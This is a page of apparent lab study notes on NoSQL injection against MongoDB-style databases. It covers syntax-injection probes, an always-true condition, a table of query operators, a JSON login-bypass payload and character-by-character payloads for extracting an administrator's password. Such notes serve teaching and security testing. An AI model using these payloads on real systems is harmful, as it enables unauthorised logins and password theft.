[Home](../README.md) / [All topics](README.md) / Injection

# NoSQL injection

> **In plain words:** SQL injection's cousin for databases such as MongoDB.

**On this page:** [What it is](#what-it-is) · [Syntax injection](#syntax-injection) · [Operator injection](#operator-injection) · [Lab techniques](#lab-techniques)

## What it is

User input changes a query in a NoSQL database. There are two types.

## Syntax injection

You break the query's syntax and add your own.

1. Add `'` to a value. A syntax error suggests a flaw.
2. Compare a false and a true condition. Different results confirm it:

```text
Gifts' && 0 && 'x
Gifts' && 1 && 'x
```

3. Add a condition that is always true:

```text
Gifts'||'1'=='1
```

## Operator injection

You add a database operator to the query.

| Operator | Meaning |
|---|---|
| `$where` | Matches items that satisfy a JavaScript expression |
| `$ne` | Not equal to a value |
| `$in` | Equal to any value in a list |
| `$regex` | Matches a pattern |

## Lab techniques

### 1. Bypass a login

```json
{"username":{"$regex":"admin.*"},"password":{"$ne":""}}
```

### 2. Extract data

The site has a user lookup.

1. Look up `administrator` instead of `wiener`.
2. Find the password length by changing the number:

```text
administrator' && this.password.length < 30 || 'a'=='b
```

3. Find each character. In Intruder, use payloads for the position and the letter:

```text
administrator' && this.password[0]=='a' || 'a'=='b
```

---

Previous: [SQLMap and SQL injection commands](09-sqlmap-and-sqli.md) | Next: [OS command injection](11-os-command-injection.md)
